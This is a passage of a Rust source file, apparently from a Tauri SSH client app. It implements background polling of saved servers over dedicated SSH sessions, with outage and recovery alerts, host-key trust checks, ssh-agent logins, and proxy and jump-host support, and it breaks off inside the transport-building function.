//! Lightweight, polling-based monitoring for saved nodes.
//!
//! Each monitored node owns a dedicated SSH session — separate from any
//! interactive session the user may have open. A per-node poller task wakes
//! every `INTERVAL_SECS`, runs a single composite script over an exec
//! channel, parses the output, and emits one `monitor-sample-{node_id}`
//! event with the resolved metrics. The frontend keeps a short ring buffer
//! per metric (~5 min) for sparklines.
//!
//! It works in the background, so it never asks for anything:
//!   * The host key has to be one a terminal takes without its prompt:
//!     accepted on this device, or vouched for by the user's known_hosts
//!     (`ssh_manager::check_host_key`).
//!   * The login is the one saved with the server, or an ssh-agent's keys.
//!   * One round-trip per poll (cheap on the server, low overhead), for the
//!     built-in readings and the node's own commands together.
//!
//! A poller goes by what the vault says now, not by what it said when the
//! poller started (`Plan`): an edit of the server, of the login, key or jump
//! host it uses, or one that comes with a sync reaches it by itself.

use std::collections::HashMap;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use std::time::Duration;

use russh::client;
use russh::keys::PublicKeyOrCertificate;
use serde::{Deserialize, Serialize};
use tauri::{AppHandle, Emitter};
use tokio::io::AsyncReadExt;
use tokio::sync::{oneshot, Mutex, Notify};

// Defaults — overridable per-app via the `monitor_settings` table.
pub const DEFAULT_INTERVAL_SECS: u64 = 5;
pub const DEFAULT_CONNECT_TIMEOUT_SECS: u64 = 10;
pub const DEFAULT_POLL_TIMEOUT_SECS: u64 = 8;
pub const DEFAULT_OUTAGE_THRESHOLD: u32 = 3;

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct MonitorSettings {
    /// Time between successful polls. Hot-applied — change takes effect on
    /// the next cycle of each poller.
    pub interval_secs: u64,
    /// Per-connect TCP / SSH timeout. Hot-applied for the next reconnect.
    pub connect_timeout_secs: u64,
    /// Per-poll exec timeout (how long we wait for the probe script's
    /// stdout to drain).
    pub poll_timeout_secs: u64,
    /// Consecutive failed polls before flagging a node as "outage". The
    /// outage event also fires through the existing app log so the user
    /// has a historical record.
    pub outage_threshold: u32,
    /// Whether to emit toast notifications on outage / recovery. When off,
    /// events are still logged but no toast is shown.
    pub notify_on_outage: bool,
    /// Whether to play an audible beep when a node crosses into outage.
    /// Independent of the visual toast — some users want one without the
    /// other. The frontend coalesces beeps via `beep_cooldown_secs` so a
    /// bulk drop (e.g. the entire fleet flapping at once) plays a single
    /// alert rather than spamming.
    #[serde(default = "default_false")]
    pub beep_on_outage: bool,
    /// Minimum seconds between consecutive beeps. The frontend rate-limits
    /// using this — any outage events landing inside the cooldown window
    /// are silently logged but don't play sound. Bumping this is the
    /// answer to "the alarm keeps screaming".
    #[serde(default = "default_beep_cooldown")]
    pub beep_cooldown_secs: u32,
}

// `#[serde(default = ...)]` attributes need a function reference, not a
// literal — these tiny helpers exist purely to satisfy that requirement
// while keeping the JSON migration story painless for users upgrading
// from a profile that doesn't have the new fields yet.
fn default_false() -> bool { false }
fn default_beep_cooldown() -> u32 { 10 }

impl Default for MonitorSettings {
    fn default() -> Self {
        Self {
            interval_secs: DEFAULT_INTERVAL_SECS,
            connect_timeout_secs: DEFAULT_CONNECT_TIMEOUT_SECS,
            poll_timeout_secs: DEFAULT_POLL_TIMEOUT_SECS,
            outage_threshold: DEFAULT_OUTAGE_THRESHOLD,
            notify_on_outage: true,
            beep_on_outage: false,
            beep_cooldown_secs: 10,
        }
    }
}

impl MonitorSettings {
    /// Clamp incoming user values to sane bounds so a typo can't break
    /// the poller (e.g. interval=0 spinning, or huge timeouts that hang
    /// the whole UI for minutes).
    pub fn sanitized(mut self) -> Self {
        self.interval_secs = self.interval_secs.clamp(1, 600);
        self.connect_timeout_secs = self.connect_timeout_secs.clamp(2, 120);
        self.poll_timeout_secs = self.poll_timeout_secs.clamp(2, 120);
        self.outage_threshold = self.outage_threshold.clamp(1, 100);
        // Cap the beep cooldown well above the polling interval so even a
        // typo can't disable the alarm entirely.
        self.beep_cooldown_secs = self.beep_cooldown_secs.clamp(0, 600);
        self
    }
}

pub type SharedSettings = Arc<Mutex<MonitorSettings>>;

/// The device's "Use keys from an ssh-agent" setting (src/util/sshAgent.ts),
/// as the page last gave it. Device-local, so not in `MonitorSettings`, which
/// is saved in the profile. A poller reads it at each connect, so a change
/// reaches running monitors at their next connect. Off until the page says,
/// so no agent is asked before then.
static USE_AGENT: AtomicBool = AtomicBool::new(false);

/// Set the device's "Use keys from an ssh-agent" setting for monitoring. The
/// page gives it at start, whenever it changes, and with each resume. Always
/// off on a phone or tablet, which has no ssh-agent.
pub fn set_use_agent(on: bool) {
    USE_AGENT.store(on && cfg!(desktop), Ordering::Relaxed);
}

// ---------------------------------------------------------------------------
// Shared state
// ---------------------------------------------------------------------------

/// One entry per monitored node. The `paused` flag is hot-toggleable from
/// the UI without restarting the poller. `stop_tx` is consumed once when
/// the monitor is removed; the poller task exits cleanly on receive.
pub struct MonitorEntry {
    pub node_id: i32,
    pub paused: Arc<Mutex<bool>>,
    /// Told when `paused` goes off, for a poller that sleeps on it (`wait_while_paused`).
    pub resumed: Notify,
    pub state: Arc<Mutex<MonitorState>>,
    /// Wrapped in `Mutex<Option<...>>` so the sender can be `take()`-en
    /// from any holder (the entry is shared via `Arc` between the map
    /// and the spawned poller, so `Arc::try_unwrap` is unreliable). On
    /// `stop_monitor` we lock, take, and `send(())` — the poller's
    /// `tokio::select!` arm on `stop_rx` fires immediately and the
    /// task exits cleanly instead of hanging until the next interval.
    pub stop_tx: Mutex<Option<oneshot::Sender<()>>>,
    /// Set when the ssh-agent was asked to sign this node's login and didn't
    /// (refused, or no answer in time), with the message to show. Until a
    /// resume (`set_paused`) or another login for the node clears it, the
    /// poller doesn't ask the agent again: a smartcard's PIN or an agent that
    /// confirms each use would otherwise prompt at every reconnect in the
    /// background.
    pub agent_stopped: Mutex<Option<String>>,
}

#[derive(Debug, Clone, Serialize, Default)]
pub struct MonitorState {
    pub connected: bool,
    pub last_error: Option<String>,
    pub last_sample_ts: Option<u64>,
    /// Consecutive failed connect / poll attempts. Reset on every successful
    /// sample. Reaches `outage_threshold` → outage event fires.
    pub consecutive_failures: u32,
    /// `now_ms()` of the first failure in the current outage streak. None
    /// means "no active outage". Used both for the recovered-event payload
    /// (duration) and for the UI to show "offline for Xm".
    pub outage_since_ms: Option<u64>,
}

pub type MonitorMap = Arc<Mutex<HashMap<i32, Arc<MonitorEntry>>>>;

/// Live snapshot of one node as returned by `monitor_list`.
#[derive(Debug, Clone, Serialize)]
pub struct MonitorInfo {
    pub node_id: i32,
    pub paused: bool,
    pub connected: bool,
    pub last_error: Option<String>,
    pub last_sample_ts: Option<u64>,
    pub consecutive_failures: u32,
    pub outage_since_ms: Option<u64>,
}

#[derive(Debug, Clone, Serialize)]
pub struct Sample {
    pub node_id: i32,
    pub ts: u64,
    /// Map of metric_key → value. Net is reported as two synthetic keys
    /// ("net_in", "net_out") so the UI can render both as separate sparklines.
    /// Custom metrics with numeric `parse` mode show up here with their id.
    pub values: HashMap<String, f64>,
    /// Per-metric error string when a single metric failed to parse (e.g.
    /// `/proc/swaps` empty on a host with no swap). The connection may still
    /// be healthy.
    pub errors: HashMap<String, String>,
    /// Text-mode custom metrics — id → trimmed string. We don't push these
    /// into `values` because they're not numeric and don't go into the
    /// sparkline ring buffer.
    pub texts: HashMap<String, String>,
}

// ---------------------------------------------------------------------------
// What a poller goes by, read from the vault (`crate::monitored_node`)
// ---------------------------------------------------------------------------

/// A node's monitoring as the vault has it.
#[derive(Debug, Clone, PartialEq)]
pub struct Node {
    /// The server's name: for messages, and for `~/.ssh/config` (its Host alias).
    pub name: String,
    pub auth: NodeAuth,
    pub metrics: Vec<String>,
    /// Without the ones held for this device's OK (approvals.rs).
    pub customs: Vec<CustomMetric>,
}

/// Where a node is and how to log in to it.
#[derive(Debug, Clone, PartialEq, Deserialize)]
pub struct NodeAuth {
    pub host: String,
    pub port: u16,
    pub username: String,
    pub password: Option<String>,
    /// PEM-encoded private key body (already pulled from `ssh_keys` table by
    /// the caller) — and its optional passphrase.
    pub private_key: Option<String>,
    pub passphrase: Option<String>,
    /// "none", "socks5", or "http". Mirrors the interactive connect path so
    /// monitoring works through the same proxy the user configured for SSH.
    pub proxy_type: String,
    pub proxy_host: Option<String>,
    pub proxy_port: Option<u16>,
    /// The node is set to log in with an ssh-agent's keys: the agent is used
    /// whatever the device's "Use keys from an ssh-agent" setting says.
    #[serde(default)]
    pub via_agent: bool,
    /// The network card chosen for the node on this device (netcard.rs),
    /// looked for at every check: one that isn't there fails the check.
    #[serde(default)]
    pub card: Option<crate::netcard::Choice>,
    /// The saved jump host the node is reached through, the way its terminal
    /// is (`ssh -J`): logged in to with its own saved login, then a channel
    /// through it to the node. One level, as in the terminal.
    #[serde(default)]
    pub jump: Option<Box<NodeAuth>>,
    /// The server's name, for `~/.ssh/config` (its Host alias) and for
    /// messages. Set for a jump host.
    #[serde(default)]
    pub name: Option<String>,
}

/// A user-defined metric. The probe loop wraps each command in BEGIN/END
/// markers so we can carve its output back out of the composite script's
/// single stdout stream — keeping us at one round-trip per poll cycle.
#[derive(Debug, Clone, PartialEq, Deserialize, Serialize)]
pub struct CustomMetric {
    /// Stable identifier used as the event key. Frontend generates it.
    pub id: String,
    pub name: String,
    /// Shell snippet, run under the login shell. Whatever it writes to
    /// stdout (and only stdout) lands in this metric's slice of the output.
    pub command: String,
    /// "number" (first numeric token), "regex" (first capture group as
    /// number), "text" (raw trimmed stdout).
    pub parse: String,
    /// Only consulted when parse=="regex".
    #[serde(default)]
    pub regex: Option<String>,
    /// Display hint for the frontend — "sparkline", "big_number", "text".
    pub display: String,
    /// Optional unit suffix shown after the number.
    #[serde(default)]
    pub unit: Option<String>,
}

type Db = Arc<std::sync::Mutex<Option<rusqlite::Connection>>>;

/// What a poller has to do, as the vault has it now.
///
/// A poller used to keep the route and login it was started with, and each
/// command that changed either had to remember to restart it. The server's
/// form did so after the first of its writes, before the jump host, the network
/// card and the protocol were saved, so the monitor went on the old way; an
/// edited login or key, and a change from another device, never reached it.
// One per poller: its size costs nothing.
#[allow(clippy::large_enum_variant)]
#[derive(Debug, PartialEq)]
enum Plan {
    Poll(Node),
    /// Its server can't be monitored as it's saved now, and why.
    Blocked(String),
    /// Not monitored any more: turned off, or the server deleted, here or on
    /// another device.
    Gone,
}

impl Plan {
    /// Where the node is and how to log in. Anything else that changes (its
    /// name, what to read there) leaves a connection as it is.
    fn route(&self) -> Option<&NodeAuth> {
        match self {
            Plan::Poll(node) => Some(&node.auth),
            Plan::Blocked(_) | Plan::Gone => None,
        }
    }
}

/// The node's plan, or `None` while the vault is busy or closed. Never waits
/// for it: a save holds it for as long as the disk takes.
fn read_plan(db: &Db, node_id: i32) -> Option<Plan> {
    let guard = db.try_lock().ok()?;
    let conn = guard.as_ref()?;
    Some(match crate::monitored_node(conn, node_id) {
        Ok(Some(node)) => Plan::Poll(node),
        Ok(None) => Plan::Gone,
        Err(why) => Plan::Blocked(why),
    })
}

/// Told after each save of the vault, which is how every edit and every sync ends.
static VAULT_SAVED: Notify = Notify::const_new();

/// The vault was saved, and is free again: a poller that waits looks whether
/// that was about its node.
pub(crate) fn vault_saved() {
    VAULT_SAVED.notify_waiters();
}

/// Waits until the vault has a plan for the node that `wanted` takes. Only a
/// save wakes it, so a node that waits costs nothing.
async fn wait_for_plan(db: &Db, node_id: i32, wanted: impl Fn(&Plan) -> bool) {
    loop {
        // Armed before the look, so a save that comes meanwhile is heard.
        let saved = VAULT_SAVED.notified();
        match read_plan(db, node_id) {
            Some(plan) if wanted(&plan) => return,
            Some(_) => saved.await,
            // Busy with another save, or closing (then the stop is on its way).
            None => tokio::time::sleep(Duration::from_millis(100)).await,
        }
    }
}

// ---------------------------------------------------------------------------
// Public entry points
// ---------------------------------------------------------------------------

/// Start (or resume) monitoring a node. Spawns the poller task and stashes
/// the entry in the map. Returns immediately — the connect happens inside
/// the spawned task so a slow / unreachable host doesn't block the caller.
/// `node` is what to start with; from then on the poller reads the vault.
pub async fn start_monitor(
    app: AppHandle,
    map: MonitorMap,
    db: Db,
    settings: SharedSettings,
    node_id: i32,
    node: Node,
) {
    // If a poller already exists for this node, stop it first so we never
    // double-poll.
    let existing = map.lock().await.remove(&node_id);
    if let Some(prev) = existing {
        if let Some(tx) = prev.stop_tx.lock().await.take() {
            let _ = tx.send(());
        }
    }

    let (stop_tx, stop_rx) = oneshot::channel::<()>();
    let entry = Arc::new(MonitorEntry {
        node_id,
        paused: Arc::new(Mutex::new(false)),
        resumed: Notify::new(),
        state: Arc::new(Mutex::new(MonitorState::default())),
        stop_tx: Mutex::new(Some(stop_tx)),
        agent_stopped: Mutex::new(None),
    });

    map.lock().await.insert(node_id, Arc::clone(&entry));

    tauri::async_runtime::spawn(run_poller(app, map, entry, db, settings, node, stop_rx));
}

pub async fn stop_monitor(map: MonitorMap, node_id: i32) {
    let removed = map.lock().await.remove(&node_id);
    if let Some(arc_entry) = removed {
        // Take the sender out of the Option and signal the poller.
        // The poller's `tokio::select!` arm on `stop_rx` fires within
        // the same tick — no waiting for the next interval like the
        // previous "paused=true and hope" pattern.
        if let Some(tx) = arc_entry.stop_tx.lock().await.take() {
            let _ = tx.send(());
        }
        // Also flip paused so any in-flight loop iteration short-circuits
        // before the select arm has a chance to run.
        *arc_entry.paused.lock().await = true;
    }
}

/// Ends every poller and empties the list (a profile is locked or switched).
/// Each one is told to stop, so one that is in the middle of a connect or a poll
/// that the server never answers hears it too, lets go of its connection and
/// of the node's password or key, and stops sending events. Pausing alone
/// left it to find out at the top of its loop, which it never reached.
pub async fn stop_all(map: MonitorMap) {
    let all: Vec<Arc<MonitorEntry>> = map.lock().await.drain().map(|(_, e)| e).collect();
    for e in all {
        if let Some(tx) = e.stop_tx.lock().await.take() {
            let _ = tx.send(());
        }
        *e.paused.lock().await = true;
    }
}

/// `fut` with a deadline, for steps that wait on a server and had none: a
/// connection that was accepted and never answered kept the poller waiting for
/// good, so the node was never reported as down.
async fn within<T, E: From<String>>(limit: Duration, fut: impl std::future::Future<Output = Result<T, E>>) -> Result<T, E> {
    tokio::time::timeout(limit, fut)
        .await
        .unwrap_or_else(|_| Err(E::from("The server didn't answer in time".to_string())))
}

pub async fn set_paused(map: MonitorMap, node_id: i32, paused: bool) -> Result<(), String> {
    let entry = map
        .lock()
        .await
        .get(&node_id)
        .cloned()
        .ok_or_else(|| format!("Node {} is not being monitored", node_id))?;
    *entry.paused.lock().await = paused;
    if !paused {
        // A resume lets the poller ask the ssh-agent again (`agent_stopped`).
        *entry.agent_stopped.lock().await = None;
        entry.resumed.notify_one();
    }
    Ok(())
}

pub async fn list(map: MonitorMap) -> Vec<MonitorInfo> {
    let map = map.lock().await;
    let mut out = Vec::with_capacity(map.len());
    for entry in map.values() {
        out.push(entry_status(entry).await);
    }
    out
}

pub async fn pause_all(map: MonitorMap) {
    let snap: Vec<Arc<MonitorEntry>> = map.lock().await.values().cloned().collect();
    for e in snap {
        *e.paused.lock().await = true;
    }
}

async fn entry_status(entry: &MonitorEntry) -> MonitorInfo {
    let paused = *entry.paused.lock().await;
    let s = entry.state.lock().await;
    MonitorInfo {
        node_id: entry.node_id,
        paused,
        connected: s.connected,
        last_error: s.last_error.clone(),
        last_sample_ts: s.last_sample_ts,
        consecutive_failures: s.consecutive_failures,
        outage_since_ms: s.outage_since_ms,
    }
}

// ---------------------------------------------------------------------------
// Poller loop
// ---------------------------------------------------------------------------

/// A paused poller sleeps here until it is resumed (true) or stopped (false).
/// On a signal and not a timer: a timer woke the CPU each second for each
/// paused node, for as long as it was listed. A resume that comes just before
/// this wait isn't lost, `notify_one` keeps it for the next `notified`.
async fn wait_while_paused(entry: &MonitorEntry, stop_rx: &mut oneshot::Receiver<()>) -> bool {
    tokio::select! {
        _ = stop_rx => false,
        _ = entry.resumed.notified() => true,
    }
}

/// The first and the longest wait between two connects to a node that fails.
const BACKOFF_MIN: Duration = Duration::from_secs(2);
const BACKOFF_MAX: Duration = Duration::from_secs(60);

async fn run_poller(
    app: AppHandle,
    map: MonitorMap,
    entry: Arc<MonitorEntry>,
    db: Db,
    settings: SharedSettings,
    node: Node,
    mut stop_rx: oneshot::Receiver<()>,
) {
    let node_id = entry.node_id;
    let mut plan = Plan::Poll(node);
    let mut last: Option<RawSnapshot> = None;
    let mut handle: Option<russh::client::Handle<MonitorHandler>> = None;
    // The jump host's connection the node's goes through, kept as long.
    let mut via: Option<russh::client::Handle<MonitorHandler>> = None;
    let mut backoff = BACKOFF_MIN;

    // Helper: record a failure, fire outage event if we just crossed the
    // threshold. Caller still has the responsibility to surface the actual
    // error to the user via mark_disconnected.
    async fn record_failure(
        app: &AppHandle,
        entry: &MonitorEntry,
        node_name: &str,
        threshold: u32,
        err: &str,
        notify: bool,
        beep: bool,
    ) {
        let (just_crossed, since_ms) = {
            let mut s = entry.state.lock().await;
            s.consecutive_failures = s.consecutive_failures.saturating_add(1);
            if s.outage_since_ms.is_none() {
                s.outage_since_ms = Some(now_ms());
            }
            let crossed = s.consecutive_failures == threshold;
            (crossed, s.outage_since_ms.unwrap_or_else(now_ms))
        };
        if just_crossed {
            // Outage event: one-shot per outage streak. The frontend toasts
            // it (when notify=true), logs it always, and the card shows a
            // persistent "Offline for Xm" badge. `beep` is a hint — the
            // frontend still applies its own cooldown to collapse bursts.
            let _ = app.emit(
                &format!("monitor-outage-{}", entry.node_id),
                serde_json::json!({
                    "node_id": entry.node_id,
                    "node_name": node_name,
                    "since_ms": since_ms,
                    "consecutive_failures": threshold,
                    "last_error": err,
                    "notify": notify,
                    "beep": beep,
                }),
            );
        }
    }

    // Recovery event: one-shot when we go from outage_since=Some → None.
    async fn record_recovery(
        app: &AppHandle,
        entry: &MonitorEntry,
        node_name: &str,
        notify: bool,
        was_outage_threshold: bool,
    ) {
        let (was_outage, since_ms, duration_ms) = {
            let mut s = entry.state.lock().await;
            let was = s.outage_since_ms.is_some();
            let since = s.outage_since_ms;
            s.consecutive_failures = 0;
            s.outage_since_ms = None;
            let duration = since.map(|t| now_ms().saturating_sub(t)).unwrap_or(0);
            (was, since.unwrap_or(0), duration)
        };
        if was_outage && was_outage_threshold {
            let _ = app.emit(
                &format!("monitor-recovered-{}", entry.node_id),
                serde_json::json!({
                    "node_id": entry.node_id,
                    "node_name": node_name,
                    "since_ms": since_ms,
                    "duration_ms": duration_ms,
                    "notify": notify,
                }),
            );
        }
    }

    loop {
        // Record the deadline BEFORE running the poll. If the poll
        // takes longer than `interval` we want the next tick to fire
        // immediately (catching up), not to drift by the cost of the
        // slow poll. Equivalent to tokio::time::interval with
        // MissedTickBehavior::Delay, but resilient to mid-flight
        // interval changes from hot-applied settings.
        let tick_started_at = std::time::Instant::now();

        // 1) Honour stop / pause / removal.
        if stop_rx.try_recv().is_ok() {
            break;
        }
        if Arc::strong_count(&entry) == 1 {
            break;
        }
        if *entry.paused.lock().await {
            mark_disconnected(&app, &entry, None).await;
            handle = None;
            via = None;
            // Pause should NOT count as outage: clear streak so a resume
            // doesn't instantly fire a recovered event.
            {
                let mut s = entry.state.lock().await;
                s.consecutive_failures = 0;
                s.outage_since_ms = None;
            }
            if !wait_while_paused(&entry, &mut stop_rx).await {
                break;
            }
            continue;
        }

        // 2) The node as the vault has it now (`Plan`).
        if let Some(now) = read_plan(&db, node_id) {
            if now.route() != plan.route() {
                // Another way there or another login: the connection made with
                // the old one goes, and the ssh-agent may be asked again.
                handle = None;
                via = None;
                backoff = BACKOFF_MIN;
                *entry.agent_stopped.lock().await = None;
            }
            plan = now;
        }
        // A profile tells its pollers to stop before it closes, so before
        // another can open: what was just read may be another profile's.
        if stop_rx.try_recv().is_ok() {
            break;
        }
        let node = match &plan {
            Plan::Poll(node) => node,
            Plan::Blocked(why) => {
                // Not a failure: no outage count, no alert.
                mark_disconnected(&app, &entry, Some(format!("Not checked: {why}."))).await;
                tokio::select! {
                    _ = &mut stop_rx => break,
                    _ = wait_for_plan(&db, node_id, |now| *now != plan) => continue,
                }
            }
            Plan::Gone => {
                let mut running = map.lock().await;
                if running.get(&node_id).is_some_and(|e| Arc::ptr_eq(e, &entry)) {
                    running.remove(&node_id);
                }
                break;
            }
        };

        // 3) Pull current settings (hot-applied each cycle).
        let cfg = settings.lock().await.clone();
        let threshold = cfg.outage_threshold;
        let notify = cfg.notify_on_outage;
        let beep = cfg.beep_on_outage;
        let connect_timeout = Duration::from_secs(cfg.connect_timeout_secs);
        let poll_timeout = Duration::from_secs(cfg.poll_timeout_secs);
        let interval = Duration::from_secs(cfg.interval_secs);

        // 4) Ensure we have a live SSH handle. Race the connect against the
        // stop signal so a Stop (profile switch, app close, toggle-off) during
        // a slow or hung handshake tears the poller down at once, instead of
        // waiting out the connect/handshake budget (up to connect_timeout * 2).
        if handle.as_ref().map(|h| h.is_closed()).unwrap_or(true) || via.as_ref().is_some_and(|v| v.is_closed()) {
            let (target, jump) = match targets(node).await {
                Ok(t) => t,
                Err(why) => {
                    // Not a failure: no outage count, no alert. Looked at
                    // again each interval, in case the config changes.
                    mark_disconnected(&app, &entry, Some(why)).await;
                    tokio::select! {
                        _ = &mut stop_rx => break,
                        _ = wait_for_plan(&db, node_id, |now| now.route() != plan.route()) => {}
                        _ = tokio::time::sleep(interval) => {}
                    }
                    continue;
                }
            };
            // Read at each connect, so a change in Settings counts from the next one.
            let use_agent = USE_AGENT.load(Ordering::Relaxed);
            let via_agent = login_uses_agent(&target.auth, use_agent) || jump.as_ref().is_some_and(|j| login_uses_agent(&j.auth, use_agent));
            // Two logins through a jump host: twice the time.
            let limit = connect_limit(connect_timeout, via_agent) * if jump.is_some() { 2 } else { 1 };
            if via_agent {
                let stopped = entry.agent_stopped.lock().await.clone();
                if let Some(why) = stopped {
                    // The agent didn't sign last time: it isn't asked again
                    // until a resume, another login for the node, or a stop.
                    // Counted as a failure then, not again now.
                    mark_disconnected(&app, &entry, Some(why)).await;
                    let go_on = tokio::select! {
                        resumed = wait_while_paused(&entry, &mut stop_rx) => resumed,
                        _ = wait_for_plan(&db, node_id, |now| now.route() != plan.route()) => true,
                    };
                    if !go_on {
                        break;
                    }
                    continue;
                }
            }
            let connected = tokio::select! {
                _ = &mut stop_rx => break,
                // Saved anew while it connects: start over, the new way.
                _ = wait_for_plan(&db, node_id, |now| now.route() != plan.route()) => continue,
                r = within(
                    limit,
                    connect_for_monitor(&db, &target, jump.as_ref(), connect_timeout, use_agent),
                ) => r,
            };
            match connected {
                Ok((h, through)) => {
                    handle = Some(h);
                    via = through;
                    backoff = BACKOFF_MIN;
                    // Not a recovery yet: only a sample is (below). A server
                    // that takes the login but fails each probe would else
                    // count 0, 1, 0, 1 and never reach the outage threshold.
                    mark_connected(&app, &entry).await;
                    // Reset differential baseline so the first sample after
                    // reconnect doesn't produce a giant nonsense CPU/net spike.
                    last = None;
                }
                Err(ConnectError { message, agent_unsigned }) => {
                    if agent_unsigned {
                        *entry.agent_stopped.lock().await = Some(message.clone());
                    }
                    record_failure(&app, &entry, &node.name, threshold, &message, notify, beep).await;
                    mark_disconnected(&app, &entry, Some(message)).await;
                    tokio::select! {
                        _ = &mut stop_rx => break,
                        // Saved anew: tried at once, not after up to a minute.
                        _ = wait_for_plan(&db, node_id, |now| now.route() != plan.route()) => {}
                        _ = tokio::time::sleep(backoff) => {}
                    }
                    backoff = (backoff * 2).min(BACKOFF_MAX);
                    continue;
                }
            }
        }

        // 5) Poll once.
        let h = handle.as_ref().unwrap();
        // Same as the connect: a Stop during a slow poll ends the poller now,
        // rather than after the per-poll exec timeout.
        let polled = tokio::select! {
            _ = &mut stop_rx => break,
            // Opening the channel and starting the probe had no limit; reading its answer has `poll_timeout`.
            r = within(poll_timeout * 3, poll_once(h, &node.customs, poll_timeout)) => r,
        };
        match polled {
            Ok(raw) => {
                let sample = compute_sample(node_id, &raw, &last, &node.metrics, &node.customs);
                last = Some(raw);
                {
                    let mut s = entry.state.lock().await;
                    s.last_sample_ts = Some(sample.ts);
                    s.connected = true;
                    s.last_error = None;
                }
                let was_outage_threshold = {
                    let s = entry.state.lock().await;
                    s.consecutive_failures >= threshold
                };
                record_recovery(&app, &entry, &node.name, notify, was_outage_threshold).await;
                let _ = app.emit(&format!("monitor-sample-{}", node_id), sample);
            }
            Err(e) => {
                eprintln!("[monitor] poll failed for node {}: {}", node_id, e);
                handle = None;
                via = None;
                record_failure(&app, &entry, &node.name, threshold, &e, notify, beep).await;
                mark_disconnected(&app, &entry, Some(e)).await;
            }
        }

        // 6) Wait until the deadline computed at the START of this
        // iteration. A poll that overran `interval` sleeps zero and
        // the next tick fires immediately — drift bounded to one
        // interval regardless of how slow a single probe gets. A change to
        // the node that is saved meanwhile counts at once.
        let now = std::time::Instant::now();
        let next_tick = tick_started_at + interval;
        let wait = if next_tick > now { next_tick - now } else { Duration::ZERO };
        tokio::select! {
            _ = &mut stop_rx => break,
            _ = wait_for_plan(&db, node_id, |now| *now != plan) => {}
            _ = tokio::time::sleep(wait) => {}
        }
    }

    mark_disconnected(&app, &entry, None).await;
}

async fn mark_connected(app: &AppHandle, entry: &MonitorEntry) {
    {
        let mut s = entry.state.lock().await;
        s.connected = true;
        s.last_error = None;
    }
    let _ = app.emit(
        &format!("monitor-status-{}", entry.node_id),
        entry_status(entry).await,
    );
}

async fn mark_disconnected(app: &AppHandle, entry: &MonitorEntry, err: Option<String>) {
    let already = {
        let s = entry.state.lock().await;
        !s.connected && s.last_error == err
    };
    if already {
        return; // avoid spamming identical status events
    }
    {
        let mut s = entry.state.lock().await;
        s.connected = false;
        s.last_error = err;
    }
    let _ = app.emit(
        &format!("monitor-status-{}", entry.node_id),
        entry_status(entry).await,
    );
}

// ---------------------------------------------------------------------------
// SSH connect
// ---------------------------------------------------------------------------

/// Trusts the host keys a terminal on this device trusts without asking
/// (`ssh_manager::check_host_key`), and turns every other one down: there's
/// nobody to ask. `refusal` then says why, for the node's status line, where
/// russh only has "Unknown server key".
pub struct MonitorHandler {
    db: Db,
    host: String,
    port: u16,
    /// What the user's known_hosts files say about the host, when "Use
    /// settings from ~/.ssh/config" is on.
    trust: Option<crate::known_hosts::HostTrust>,
    refusal: Arc<std::sync::Mutex<Option<String>>>,
}

impl client::Handler for MonitorHandler {
    type Error = russh::Error;

    async fn check_server_key(
        &mut self,
        offered: &PublicKeyOrCertificate,
    ) -> Result<bool, Self::Error> {
        let check = crate::ssh_manager::check_host_key(&self.db, self.trust.as_ref(), &self.host, self.port, offered);
        let Some(why) = host_key_refusal(check) else { return Ok(true) };
        if let Ok(mut refusal) = self.refusal.lock() {
            *refusal = Some(why);
        }
        Ok(false)
    }
}

const HOST_KEY_NEW: &str = "The server's host key isn't trusted on this device yet, and monitoring can't ask about it. Open a terminal to the server once and accept its key.";
const HOST_KEY_CHANGED: &str = "The server shows another host key than the one trusted for it, so monitoring didn't log in. Open a terminal to the server to compare the two.";

/// Why monitoring doesn't log in to a server with this host key; none: it's trusted.
fn host_key_refusal(check: crate::ssh_manager::HostKeyCheck) -> Option<String> {
    use crate::ssh_manager::HostKeyCheck;
    let (text, note) = match check {
        HostKeyCheck::Trusted { .. } => return None,
        HostKeyCheck::Refused(why) => return Some(format!("Host key refused: {why}.")),
        HostKeyCheck::Ask { changed: true, note, .. } => (HOST_KEY_CHANGED, note),
        HostKeyCheck::Ask { changed: false, note, .. } => (HOST_KEY_NEW, note),
    };
    // What known_hosts has to say: it lists another key, or only other kinds.
    Some(match note {
        Some(note) => format!("{text} {note}"),
        None => text.to_string(),
    })
}

/// Trait-object wrapper so we can hand russh's `connect_stream` either a
/// direct TcpStream, a tokio_socks SOCKS5 stream, or a CONNECT-tunneled
/// TcpStream — depending on the node's proxy config — via the same path.
trait AsyncStream: tokio::io::AsyncRead + tokio::io::AsyncWrite + Unpin + Send + 'static {}
impl<T: tokio::io::AsyncRead + tokio::io::AsyncWrite + Unpin + Send + 'static> AsyncStream for T {}

struct StreamBox(Box<dyn AsyncStream>);
impl tokio::io::AsyncRead for StreamBox {
    fn poll_read(
        mut self: std::pin::Pin<&mut Self>,
        cx: &mut std::task::Context<'_>,
        buf: &mut tokio::io::ReadBuf<'_>,
    ) -> std::task::Poll<std::io::Result<()>> {
        std::pin::Pin::new(&mut *self.0).poll_read(cx, buf)
    }
}
impl tokio::io::AsyncWrite for StreamBox {
    fn poll_write(
        mut self: std::pin::Pin<&mut Self>,
        cx: &mut std::task::Context<'_>,
        buf: &[u8],
    ) -> std::task::Poll<std::io::Result<usize>> {
        std::pin::Pin::new(&mut *self.0).poll_write(cx, buf)
    }
    fn poll_flush(
        mut self: std::pin::Pin<&mut Self>,
        cx: &mut std::task::Context<'_>,
    ) -> std::task::Poll<std::io::Result<()>> {
        std::pin::Pin::new(&mut *self.0).poll_flush(cx)
    }
    fn poll_shutdown(
        mut self: std::pin::Pin<&mut Self>,
        cx: &mut std::task::Context<'_>,
    ) -> std::task::Poll<std::io::Result<()>> {
        std::pin::Pin::new(&mut *self.0).poll_shutdown(cx)
    }
}

/// Build the underlying transport, honouring the node's proxy settings.
/// Same matrix as the interactive connect path, kept narrow to the three
/// kinds we already support there.
async fn open_transport(auth: &NodeAuth, connect_timeout: Duration) -> Result<Box<dyn AsyncStream>, String> {
    let card = match &auth.card {
        Some(choice) => Some(crate::netcard::find(choice).await?.ok_or_else(|| crate::netcard::missing(&choice.name, "this server"))?),
        None => None,
    };
    match auth.proxy_type.as_str() {
        "socks5" => {
            let p_host = auth.proxy_host.as_deref().filter(|s| !s.is_empty())
                .ok_or("SOCKS5 proxy host is empty")?;
            let p_port = auth.proxy_port.unwrap_or(1080);
            let proxy_addr = format!("{}:{}", p_host, p_port);
            let stream = tokio::time::timeout(
                connect_timeout,
